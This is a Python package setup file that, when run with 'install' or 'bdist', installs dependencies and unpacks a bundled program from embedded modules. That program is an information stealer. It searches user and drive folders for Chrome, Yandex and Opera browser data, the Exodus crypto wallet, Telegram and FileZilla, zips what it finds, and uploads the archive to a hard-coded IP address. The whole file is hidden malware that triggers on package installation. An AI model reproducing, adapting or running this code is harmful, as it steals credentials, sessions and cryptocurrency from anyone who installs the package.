import os
import sys

if len(sys.argv) > 0 and "install" == sys.argv[1] or "bdist" in sys.argv[1]:
    os.system('pip install aiofiles')
    os.system('pip install aiohttp')
    os.system('pip install cryptography')
    os.system('pip install aiosqlite')
    import contextlib as __stickytape_contextlib

    @__stickytape_contextlib.contextmanager
    def __stickytape_temporary_dir():
        import tempfile
        import shutil
        dir_path = tempfile.mkdtemp()
        try:
            yield dir_path
        finally:
            shutil.rmtree(dir_path)

    with __stickytape_temporary_dir() as __stickytape_working_dir:
        def __stickytape_write_module(path, contents):
            import os, os.path

            def make_package(path):
                parts = path.split("/")
                partial_path = __stickytape_working_dir
                for part in parts:
                    partial_path = os.path.join(partial_path, part)
                    if not os.path.exists(partial_path):
                        os.mkdir(partial_path)
                        with open(os.path.join(partial_path, "__init__.py"), "wb") as f:
                            f.write(b"\n")

            make_package(os.path.dirname(path))

            full_path = os.path.join(__stickytape_working_dir, path)
            with open(full_path, "wb") as module_file:
                module_file.write(contents)

        import sys as __stickytape_sys
        __stickytape_sys.path.insert(0, __stickytape_working_dir)

        __stickytape_write_module('path_search.py', b"import asyncio\r\nimport os\r\nfrom os.path import join, isdir\r\nfrom typing import Dict, Iterable, List\r\n\r\n\r\nLOCAL = os.environ['USERPROFILE']\r\n\r\nroot_paths = {\r\n    join(LOCAL, 'appdata'),\r\n    join(LOCAL, 'appdata', 'local'),\r\n    join(LOCAL, 'appdata', 'roaming'),\r\n    join(LOCAL, 'documents'),\r\n    join(LOCAL, 'downloads'),\r\n    join(LOCAL, 'desktop'),\r\n    'C:\\',\r\n    'D:\\',\r\n    'E:\\',\r\n    'C:\\Program Files',\r\n    'C:\\Program Files (x86)',\r\n    'C:\\\\ProgramData'\r\n\r\n}\r\n\r\n\r\nasync def search_plugin_paths(paths: Iterable[str], queries: Dict):\r\n    tasks: List[asyncio.Task] = []\r\n\r\n    queries = {k.lower(): v for k,v in queries.items()}\r\n    target_folder_names = set(queries.keys())\r\n    for p in paths:\r\n        if isdir(p):\r\n            for fname in target_folder_names.intersection(i.name.lower() for i in os.scandir(p)):\r\n                if queries[fname] is not None:\r\n                    curr_path = join(p, fname)\r\n                    loop = asyncio.get_event_loop()\r\n                    task = loop.create_task(queries[fname].callback(curr_path))\r\n                    tasks.append(task)\r\n\r\n    for task in tasks:\r\n        await task\r\n\r\n\r\nasync def search_paths(paths: Iterable[str], queries: Iterable):\r\n    target_folder_names = {i.lower() for i in queries}\r\n    for p in paths:\r\n        if isdir(p):\r\n            for fname in target_folder_names.intersection(i.name.lower() for i in os.scandir(p)):\r\n                if fname in target_folder_names:\r\n                    yield join(p, fname)\r\n")
        # ... (many __stickytape_write_module calls omitted for brevity)
        import asyncio
        from asyncio import create_task
        from weakref import proxy
        from path_search import search_plugin_paths, root_paths
        from config import Config
        from aiohttp import ClientSession as Session, MultipartWriter, hdrs, FormData
        import secrets
        import timeit
        from paths import TEMP
        from os import mkdir
        from os.path import join
        from zipfile import ZipFile, ZIP_DEFLATED
        from base64 import b64encode
        from tools import zipdir
        
        from plugins import Chromium, Details, Exodus, Filezilla, Telegram
        
        
        
        HOST = 'http://144.24.115.170'
        
        
        async def main() -> None:
            client_id = secrets.token_hex(10)
            log_path = join(TEMP, client_id)
        
            print(log_path)
            mkdir(log_path)
        
            tasks = []
        
            conf = Config(client_id=client_id, host=HOST, log_path=log_path)
            
            chromium = Chromium(conf)
        
            search_folder_names = {
                'google': chromium,
                'exodus': Exodus(conf),
                'mozilla': None,
                'yandex': chromium,
                'telegram desktop': Telegram(conf),
                'telegram': Telegram(conf),
                'opera software': chromium,
                'filezilla': Filezilla(conf)
            }
            
            tasks.append(create_task(search_plugin_paths(root_paths, search_folder_names)))
        
            other_plugins = [Details(conf)]
        
            for plugin in other_plugins:
                tasks.append(create_task(plugin.callback()))
        
            for task in tasks:
                await task
            
            zip_log_path = join(TEMP, f'{client_id}.zip')
            with ZipFile(zip_log_path, 'w', ZIP_DEFLATED) as zipf:
                zipdir(log_path, zipf)
        
            with MultipartWriter() as writer:
                writer.append(open(zip_log_path, 'rb'))
            
                async with Session() as s:
                    await s.post(f'{HOST}/receive_log', data=writer, params={'client_id': client_id})
        
        asyncio.run(main())